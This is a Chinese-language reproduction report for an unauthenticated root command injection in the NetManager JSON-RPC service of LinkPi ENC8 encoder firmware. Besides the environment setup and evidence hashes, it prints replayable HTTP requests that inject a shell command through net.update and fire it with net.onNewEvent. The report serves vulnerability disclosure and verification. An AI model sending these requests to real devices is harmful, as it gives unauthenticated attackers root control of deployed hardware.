# VULN-netmanager-rpc-cmd-injection —— LinkPi ENC8 20260930 NetManager JSON-RPC 未认证命令注入（`/RPC2 net.update` + `net.onNewEvent dhcpDone` → `system()` 拼接，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：`/link/bin/NetManager`（JSON-RPC，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - nginx 把 `/RPC2` 反代到 127.0.0.1:6002 且无鉴权；NetManager 的 `net.update` 接受任意字段并让其成为当前网络状态。
  - `net.onNewEvent` 的 `dhcpDone` 事件触发时，NetManager 用 `system()` 把状态字段拼进 shell 命令（如对 gw 执行命令），未转义。
- 触发：未认证 `POST /RPC2 net.update` 写入带 `; <cmd> ;` 的 gw → `POST /RPC2 net.onNewEvent`（dhcpDone）→ root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 显示 gw=`nmk_<hex>`。
  - `net.onNewEvent(dhcpDone)` 返回 `{"result":null}`；`GET /config/nm_8ad28a16.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（440 帧，sha256 `56482ef2bd5df79d779838b465ee840cb765606eb71f6685418ef4896f94e445`）、`poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 前置条件：NetManager 必须运行（真机 `init.sh` 第 16 行无条件拉起；`app.sh` 的 `default_programs` 也含它）。
- 本实验容器内：镜像只起 php-fpm/nginx，用 docker exec 手工启动 `. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1`（ENC8 是 aarch64，原生运行）；之后 `/RPC2` 反代到 127.0.0.1:6002。
- 不需要会话、Digest、任何 header/凭据；不需要设备重启。
- 不覆盖：其他 RPC 后端（`/RPC`→6001、`/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、`/RPC8`→7040、`/RPC9`→7050）；NetManager 其它方法（`net.getState`/`net.scanWifi`/`net.setSimpleWifi`/`net.update` 以外）未逐个审。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（ENC8 为 aarch64，直接原生运行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc8_20260930 /hostbin/busybox sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/nm_eb29f9c8.txt` | 404 | 153 |
| 30 | `POST /RPC2` | 200 | 58 |
| 44 | `POST /RPC2` | 200 | 3424 |
| 58 | `POST /RPC2` | 200 | 3424 |
| 73 | `POST /RPC2` | 200 | 3424 |
| 86 | `POST /RPC2` | 200 | 3424 |
| 100 | `POST /RPC2` | 200 | 3424 |
| 114 | `POST /RPC2` | 200 | 3424 |
| 128 | `POST /RPC2` | 200 | 3424 |
| 142 | `POST /RPC2` | 200 | 3424 |
| 156 | `POST /RPC2` | 200 | 3424 |
| 170 | `POST /RPC2` | 200 | 3424 |
| 184 | `POST /RPC2` | 200 | 3424 |
| 199 | `POST /RPC2` | 200 | 3424 |
| 212 | `POST /RPC2` | 200 | 3424 |
| 226 | `POST /RPC2` | 200 | 3424 |
| 240 | `POST /RPC2` | 200 | 3424 |
| 254 | `POST /RPC2` | 200 | 3424 |
| 268 | `POST /RPC2` | 200 | 3424 |
| 282 | `POST /RPC2` | 200 | 3424 |
| 296 | `POST /RPC2` | 200 | 3424 |
| 310 | `POST /RPC2` | 200 | 3424 |
| 324 | `POST /RPC2` | 200 | 3424 |
| 338 | `POST /RPC2` | 200 | 3424 |
| 353 | `POST /RPC2` | 200 | 3433 |
| 366 | `POST /RPC2` | 200 | 58 |
| 379 | `GET /config/nm_eb29f9c8.txt` | 200 | 51 |
| 392 | `POST /RPC2` | 200 | 58 |
| 407 | `POST /RPC2` | 200 | 3433 |
| 420 | `POST /RPC2` | 200 | 58 |
| 433 | `GET /config/nm_src_3a61023c.txt` | 200 | 7050 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=082b1f9f41df6a05d53eda32ebfbed27; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_eb29f9c8.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_43a85f\", \"interface\": {\"nmk_43a85f\": {\"ip\": \"A; id > /link/config/nm_eb29f9c8.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_eb29f9c8.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_3a61023c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ed2fba778eda01ad2ddf21e1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  10: 0100007F:AACC 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        0 454512847 2 0000000092ca6c00 20 0 0 10 -1
  24: 170011AC:0050 0141A8C0:DD61 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-netmanager-rpc-cmd-injection.pcap`：**440 帧**；sha256 `56482ef2bd5df79d779838b465ee840cb765606eb71f6685418ef4896f94e445`
- nonce：`RV-ed2fba778eda01ad2ddf21e1`（MANIFEST 同名；PCAP 原始字节出现 **32** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57818`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/nm_eb29f9c8.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `trigger: net.getState() shows the attacker state as current gw: gw='nmk_43a85f' (expected 'nmk_43a85f')` |
| PASS | `trigger: POST /RPC2 net.onNewEvent(dhcpDone) accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `readback: GET /config/nm_eb29f9c8.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.23', 80, '192.168.65.1', 56673)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- NetManager 其余 RPC 方法。
- 其他 RPC 后端。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-netmanager-rpc-cmd-injection.md`
